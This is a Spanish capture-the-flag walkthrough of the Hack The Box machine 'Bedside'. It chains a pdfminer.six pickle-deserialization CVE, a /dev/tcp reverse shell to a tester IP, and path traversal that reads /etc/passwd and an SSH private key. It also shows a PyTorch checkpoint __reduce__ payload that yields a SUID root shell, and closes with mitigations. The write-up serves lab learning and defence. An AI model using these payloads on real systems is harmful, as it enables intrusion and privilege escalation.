---
title: "HTB Walkthrough: Bedside"
date: 2026-07-21
draft: false
description: "Walkthrough completo de la máquina Bedside de Hack The Box. Dificultad Media, Linux. RCE no autenticada en pdfminer.six (CVE-2025-64512) vía subida de PDF malicioso con ruta /Encoding de fuente Type0 que apunta a un pickle serializado → shell como datawrangler en contenedor Docker → LFI/Path Traversal en servicio interno (puerto 3000) → robo de clave SSH privada de developer → escalada de privilegios vía deserialización insegura de checkpoints PyTorch (torch.load) en un script sudo restringido, aprovechando un volumen compartido /datastore entre el contenedor y el host."
tags: ["HackTheBox", "Linux", "Medium", "pdfminer", "CVE-2025-64512", "RCE", "Pickle", "Deserialization", "Docker", "LFI", "PathTraversal", "PyTorch", "sudo", "PrivilegeEscalation", "writeups"]
categories: ["HTB Walkthroughs"]
series: ["HackTheBox CPTS"]
---

{{< lead >}}
Walkthrough de **Bedside** en Hack The Box. Máquina de dificultad **Media** con **Linux**. El fuzzing de vhosts revela `research.bedside.htb`, un portal de subida de ficheros cuya cabecera `X-Powered-By: pdfminer.six` delata la librería de procesamiento de PDFs. La vulnerabilidad **CVE-2025-64512** permite forjar un PDF con una fuente Type0 cuyo campo `/Encoding` apunta (mediante path traversal URL-encoded) a un **pickle serializado** subido previamente, logrando **RCE como `datawrangler`** dentro de un contenedor Docker. Desde allí, un **Path Traversal en un servicio interno** (puerto 3000) expone la clave SSH privada de `developer`. En el host, `sudo -l` revela que `developer` puede ejecutar sin contraseña `bedside_trainer.py`, un script que llama a **`torch.load()`** sobre el checkpoint más reciente de `/datastore/checkpoints` — un volumen compartido escribible desde el contenedor. Forjar un checkpoint con `__reduce__` → `os.system(...)` y depositarlo vía el contenedor culmina en **RCE como root**.
{{< /lead >}}

{{< badge >}}HackTheBox{{< /badge >}}
{{< badge >}}Linux{{< /badge >}}
{{< badge >}}Medium{{< /badge >}}

---

## 🗺️ Información de la Máquina

| Campo          | Detalle |
|----------------|---------|
| **Nombre**     | Bedside |
| **SO**         | Linux (Debian — host + contenedor Docker) |
| **Dificultad** | Media |
| **IP**         | 10.129.33.76 |
| **vhosts**     | `bedside.htb`, `research.bedside.htb` |
| **Técnicas**   | CVE-2025-64512 (pdfminer.six RCE) · pickle deserialization · Docker escape via shared volume · LFI/Path Traversal · PyTorch `torch.load()` unsafe deserialization · sudoers NOPASSWD |

---

## 1. Reconocimiento

### 1.1 Escaneo de Puertos

```bash
nmap -p- --open -sS --min-rate 5000 -n -Pn 10.129.33.76
```

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

```bash
echo "10.129.33.76 bedside.htb" >> /etc/hosts
nmap -sC -sV -p80 10.129.33.76
```

```
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.68
|_http-title: Bedside Clinic - bedside.htb
|_http-server-header: Apache/2.4.68 (Debian)
```

### 1.2 Fuzzing de Subdominios (vhosts)

```bash
ffuf -u http://bedside.htb -H "Host: FUZZ.bedside.htb" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -mc 200,301,302 -ac
```

```
research    [Status: 200, Size: 3152, Words: 313, Lines: 80, Duration: 42ms]
```

```bash
echo "10.129.33.76 research.bedside.htb" >> /etc/hosts
```

> **🔍 Hallazgo clave:** existe un subdominio `research.bedside.htb` con un **portal de subida de ficheros** ("Bedside Research Portal"), pensado para que el personal suba radiografías, escáneres y documentos de investigación con destino a un flujo de entrenamiento de IA.

---

## 2. Análisis del Portal de Subida

El portal indica los formatos aceptados:

```
Important Notice: Please only upload files in the accepted formats:
jpeg, jpg, png, bmp, tiff, dcm, pdf.
Collections can be uploaded as archives.
```

Subiendo un PNG mínimo, la respuesta revela algo crítico en sus cabeceras:

```bash
curl -s -F "uploadFile=@minimal.png" http://research.bedside.htb/ -v 2>&1 | grep -i powered
```

```
< X-Powered-By: pdfminer.six
```

> **🔍 Hallazgo clave — `X-Powered-By: pdfminer.six`:** el backend usa la librería Python **`pdfminer.six`** para procesar los ficheros subidos (extracción de texto/metadatos de PDFs antes de alimentarlos al pipeline de IA).

También se confirma que el servidor valida el contenido real del fichero contra su extensión (no la cabecera `Content-Type`). Los `.pdf` están en la lista permitida y los acepta directamente.

---

## 3. Identificación de la Vulnerabilidad — CVE-2025-64512

```
https://github.com/pdfminer/pdfminer.six/security/advisories/GHSA-wf5f-4jwr-ppcp
CVE-2025-64512
```

> **🧠 Naturaleza de la vulnerabilidad:** al procesar una fuente **Type0** dentro de un PDF, `pdfminer.six` resuelve el nombre del campo `/Encoding` para localizar el recurso CMap correspondiente. Ese nombre **no se sanea correctamente**: codificando `/` como `#2F` se puede construir una ruta que apunte a un **fichero arbitrario ya presente en el servidor**. `pdfminer.six` interpreta el contenido de ese recurso como un objeto **serializado (pickle)** — si controlamos ese fichero, controlamos la ejecución de código.

El ataque tiene **dos etapas**: primero subir el payload (un pickle comprimido con el comando), después subir un PDF "disparador" cuya fuente apunta, mediante el path del `/Encoding`, a ese payload.

---

## 4. Explotación — RCE en Dos Etapas (CVE-2025-64512)

### 4.1 Generar el Payload y el PDF Disparador

```bash
python3 gen_payload.py \
  --path "/var/www/research.bedside.htb/uploads/payload4" \
  --command "bash -c 'bash -i >& /dev/tcp/10.10.14.211/4444 0>&1'" \
  --pdf-out trigger4.pdf --gz-out payload4.pickle.gz
```

```
[+] Trigger PDF written to:    trigger4.pdf
[+] Pickle payload written to: payload4.pickle.gz
[+] On the target, the pickle payload MUST end up saved at:
    /var/www/research.bedside.htb/uploads/payload4.pickle.gz
[+] Command that will run when the PDF is processed:
    bash -c 'bash -i >& /dev/tcp/10.10.14.211/4444 0>&1'
```

### 4.2 Subir el Payload Serializado

```bash
curl -s -F "uploadFile=@payload4.pickle.gz" http://research.bedside.htb/
```

```
<div class="message">File uploaded successfully: payload4.pickle.gz</div>
```

### 4.3 Subir el PDF Disparador

El PDF contiene una fuente Type0 con el campo `/Encoding` apuntando (URL-encoded) al payload:

```
/Encoding /#2Fvar#2Fwww#2Fresearch.bedside.htb#2Fuploads#2Fpayload4
```

```bash
curl -s -F "uploadFile=@trigger4.pdf" http://research.bedside.htb/
```

```
<div class="message">File uploaded successfully: trigger4.pdf</div>
```

> En cuanto el backend procesa `trigger4.pdf` con `pdfminer.six`, resuelve la ruta del `/Encoding`, carga `payload4.pickle.gz` y lo **deserializa** — ejecutando el comando embebido.

### 4.4 Recepción de la Shell

```bash
nc -lnvp 4444
```

```
Connection received on 10.129.33.76 32912
datawrangler@data-wrangler:/app$ id
uid=988(datawrangler) gid=1001(dataops) groups=1001(dataops)
```

### Shell Estable

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm; stty rows 40 cols 150
```

---

## 5. Reconocimiento del Contenedor

```bash
ls -la /
```

```
-rwxr-xr-x  1 root root        0 Nov 11  2025 .dockerenv
drwxrwx---  8 datawrangler dataops 4096 Jul 13 13:00 datastore
```

```bash
mount | grep datastore
```

```
/dev/sda4 on /datastore type ext4 (rw,relatime,errors=remount-ro)
```

> **🔍 Hallazgos clave:** `.dockerenv` confirma que estamos dentro de un **contenedor Docker**. `/datastore` está montado desde un **dispositivo de bloque real** (`/dev/sda4`) — es un **volumen compartido con el host**, escribible por `datawrangler` (grupo `dataops`).

---

## 6. LFI/Path Traversal en el Servicio Interno (Puerto 3000)

```bash
curl -s --path-as-is "http://127.0.0.1:3000/../../../../etc/passwd"
```

```
root:x:0:0:root:/root:/bin/bash
...
developer:x:1000:1000:developer,,,:/home/developer:/bin/bash
datawrangler:x:988:1001::/home/datawrangler:/bin/sh
```

> **🔍 Vulnerabilidad identificada:** el servicio interno en el puerto 3000 no sanea la ruta solicitada — **Path Traversal / LFI** permite leer cualquier fichero accesible por su proceso.

```bash
curl -s --path-as-is "http://127.0.0.1:3000/../../../../home/developer/.ssh/id_rsa"
```

```
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
...
-----END OPENSSH PRIVATE KEY-----
```

### Acceso SSH como `developer`

```bash
chmod 600 developer_key
ssh -i developer_key developer@10.129.33.76
```

```
developer@bedside:~$ id
uid=1000(developer) gid=1000(developer) groups=1000(developer),100(users)
```

---

## 7. User Flag

```bash
cat ~/user.txt
```

> 🔑 User flag obtenida.

---

## 8. Enumeración de Privilegios

```bash
sudo -l
```

```
User developer may run the following commands on bedside:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

> ⚠️ La regla coincide únicamente con la invocación exacta, **sin argumentos**.

Revisando `bedside_trainer.py`, su flujo es:

1. Carga un dataloader desde `/datastore/processed` (requiere imágenes válidas).
2. `find_latest_checkpoint()` → toma el `.pt` **más reciente** de `/datastore/checkpoints`.
3. `CheckpointLoader` → llama a **`torch.load()`** → **deserialización con `pickle`**.

```bash
python3 -c "import torch; print(torch.__version__)"
```

```
2.5.0+cpu
```

> **🔍 Vulnerabilidad identificada:** en versiones de PyTorch **anteriores a la 2.6**, `torch.load()` usa `weights_only=False` por defecto — permite deserializar **objetos Python arbitrarios vía `pickle`**. Si controlamos el `.pt` más reciente en `/datastore/checkpoints` y el script corre como root vía `sudo`, controlamos la ejecución de código como root.

**Ruta de explotación:**
- `developer` no puede escribir en `/datastore/checkpoints` directamente (no es del grupo `dataops`).
- `datawrangler` (contenedor, grupo `dataops`) sí puede escribir en `/datastore`.
- `/datastore` es un **volumen compartido** con el host → lo escrito desde el contenedor es visible para el proceso root del host.

---

## 9. Escalada de Privilegios — `torch.load()` Deserialización Insegura

### Paso 1 — Forjar el Checkpoint Malicioso (en el host, como `developer`)

```python
# /tmp/mkckpt.py
import torch, os

class Evil:
    def __reduce__(self):
        return (os.system, ("cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash",))

torch.save({"model": Evil()}, "/tmp/checkpoint_epoch_999.pt")
```

```bash
python3 /tmp/mkckpt.py
```

> **🧠 Por qué funciona:** `torch.save()` serializa el objeto `Evil` con `pickle`. Al definir `__reduce__`, se indica qué función y argumentos ejecutar al deserializar — `os.system(...)`. Cuando `bedside_trainer.py` llame a `torch.load()`, Python ejecutará ese comando **antes** de que el script compruebe el tipo del resultado.

### Paso 2 — Servir el Checkpoint por HTTP desde el Host

```bash
cd /tmp && python3 -m http.server 9001
```

### Paso 3 — Descargar en el Contenedor al Volumen Compartido

```bash
# Dentro del contenedor (como datawrangler)
curl http://127.0.0.1:9001/checkpoint_epoch_999.pt \
  -o /datastore/checkpoints/checkpoint_epoch_999.pt
touch /datastore/checkpoints/checkpoint_epoch_999.pt
rm -f /datastore/processed/*.txt
```

### Paso 4 — Depositar una Imagen Válida para el Dataloader

```python
# Para que MONAI no falle con el directorio processed/ vacío
import struct, zlib

def chunk(tag, data):
    return struct.pack('>I', len(data)) + tag + data + \
           struct.pack('>I', zlib.crc32(tag+data) & 0xffffffff)

sig  = b'\x89PNG\r\n\x1a\n'
ihdr = chunk(b'IHDR', struct.pack('>IIBBBBB', 64, 64, 8, 0, 0, 0, 0))
raw  = (b'\x00' + bytes([128])*64) * 64
idat = chunk(b'IDAT', zlib.compress(raw))
iend = chunk(b'IEND', b'')

open('/datastore/processed/dummy.png', 'wb').write(sig + ihdr + idat + iend)
```

### Paso 5 — Ejecutar el Comando sudo (en el host, como `developer`)

```bash
sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

```
INFO | Found checkpoint /datastore/checkpoints/checkpoint_epoch_999.pt,
      loading with CheckpointLoader (callable mode)...
Traceback (most recent call last):
  ...
TypeError: Expected state_dict to be dict-like, got <class 'int'>.
```

> **✅ El `Traceback` no importa.** Para cuando el script comprueba el tipo del `state_dict`, **la deserialización ya se completó** y el comando ya se ejecutó como root.

### Paso 6 — Shell con EUID 0

```bash
/var/tmp/rootbash -p
```

```
rootbash-5.2# id
uid=1000(developer) gid=1000(developer) euid=0(root) groups=1000(developer),100(users)
```

---

## 10. Root Flag

```bash
cat /root/root.txt
```

> 🏁 Root flag obtenida.

---

## 11. Resumen y Lecciones Aprendidas

**Cadena de compromiso:**

1. **Reconocimiento** → Nmap revela SSH y HTTP. Fuzzing de vhosts descubre `research.bedside.htb`.
2. **Information disclosure** → Cabecera `X-Powered-By: pdfminer.six` revela la librería de procesamiento.
3. **CVE-2025-64512** → PDF con fuente Type0 cuyo `/Encoding` apunta (URL-encoded) a un pickle serializado subido previamente. El backend lo deserializa al procesar el PDF → RCE como `datawrangler`.
4. **Reconocimiento del contenedor** → `.dockerenv` confirma Docker. `/datastore` es un volumen compartido montado desde `/dev/sda4`, escribible por `dataops`.
5. **LFI en puerto 3000** → Path Traversal no saneado en el servicio interno → lectura de `/home/developer/.ssh/id_rsa`.
6. **SSH como `developer`** → User flag.
7. **sudo -l** → `NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py`.
8. **Análisis del script** → `torch.load()` sobre el `.pt` más reciente de `/datastore/checkpoints` sin `weights_only=True` (PyTorch 2.5, anterior a 2.6).
9. **Checkpoint malicioso** → Forjado en el host con `__reduce__` → `os.system(...)`, depositado en `/datastore/checkpoints` desde el contenedor (vía volumen compartido).
10. **sudo bedside_trainer.py** → deserializa el checkpoint como root → `cp /bin/bash /var/tmp/rootbash && chmod 4755`.
11. **`/var/tmp/rootbash -p`** → `euid=0`. Root flag.

**Qué aprendí de esta máquina:**

- **Una cabecera `X-Powered-By` puede ser tan valiosa como el propio servicio.** Revelar la librería de procesamiento interno permitió buscar CVEs específicos con precisión. Eliminar o generalizar cabeceras como `X-Powered-By` y `Server` es un control defensivo trivial con alto impacto en la superficie de ataque.

- **CVE-2025-64512 ilustra que los parsers de documentos complejos son vectores de ataque de primer orden.** PDF, DOCX, XLS: cada uno implementa esquemas de resolución de recursos que, si no sanean los nombres, permiten path traversal hacia el sistema de ficheros. El problema no es el formato — es no tratar los valores de metadatos como entrada no confiable. El principio de "nunca confiar en datos del documento" se aplica tanto al contenido del PDF como a sus referencias internas.

- **La deserialización de pickle es RCE por diseño.** No existe ninguna forma segura de deserializar un pickle arbitrario. El único control preventivo real es no exponer `pickle.loads()` (ni `torch.load()` sin `weights_only=True`) a datos que un usuario de menor privilegio pueda influir. Incluso indirectamente — como en esta máquina, donde el canal de influencia era un volumen compartido.

- **Un volumen compartido entre un contenedor y el host es un canal de privilegio si los procesos que lo consumen tienen distinto nivel.** El contenedor corría como `datawrangler` sin privilegios; el host corría `bedside_trainer.py` como root vía `sudo`. El volumen `datastore` era el puente. Cualquier arquitectura donde un proceso sin privilegios puede escribir datos que un proceso con privilegios deserializa sin validación es inherentemente insegura.

- **`torch.load()` sin `weights_only=True` es equivalente a `pickle.loads()`.** La decisión de PyTorch de cambiar el comportamiento por defecto en la versión 2.6 fue precisamente por este tipo de ataques. En entornos donde los checkpoints pueden venir de fuentes no completamente confiables (compartidos entre equipos, montados en volúmenes, descargados de registros), `weights_only=True` y la validación de la procedencia del fichero (firma criptográfica, hash) son controles obligatorios.

- **Las reglas de `sudoers` que invocan scripts que deserializan datos externos crean rutas de escalada casi inevitables.** La regla `NOPASSWD: python3 bedside_trainer.py` era irrevocable para `developer`. Cualquier auditoría de `sudoers` debería incluir revisar no solo qué binario se permite, sino qué hace ese binario con los datos que encuentra en el sistema de ficheros — especialmente si esos datos son accesibles por entidades de menor privilegio.

**Mitigaciones:**

| Vector | Mitigación |
|--------|------------|
| CVE-2025-64512 — RCE en `pdfminer.six` vía `/Encoding` | Actualizar `pdfminer.six` a la versión parcheada; procesar ficheros subidos en un sandbox aislado sin acceso al sistema de ficheros del servidor |
| Validación de subida basada solo en extensión/firma | Combinar validación de contenido con procesamiento en entorno aislado; no asumir que "formato permitido" implica "seguro de procesar" |
| Path Traversal / LFI en servicio interno (puerto 3000) | Sanear y normalizar rutas con `os.path.realpath` + comprobación de prefijo; restringir a un directorio raíz |
| Clave SSH privada legible por el proceso del servicio interno | Permisos mínimos (`600`) y aislar directorios `$HOME` de procesos de servicio |
| `torch.load()` sin `weights_only=True` sobre datos controlables por usuario de menor privilegio | Actualizar a PyTorch ≥ 2.6 y usar `weights_only=True`; nunca cargar checkpoints cuya procedencia no esté validada criptográficamente cuando el cargador tiene privilegios elevados |
| Volumen compartido escribible entre contenedor y host, consumido por proceso root | Separar volúmenes por nivel de confianza; validar firma/hash de artefactos antes de cargarlos como root; evitar que procesos sin privilegios puedan influir en los datos que procesos privilegiados deserializan |
| `sudoers` NOPASSWD sobre script que deserializa datos externos | Auditar qué hace el script con los datos del sistema de ficheros; aplicar principio de mínimo privilegio; usar un usuario dedicado para el trainer con acceso de solo lectura a los checkpoints |
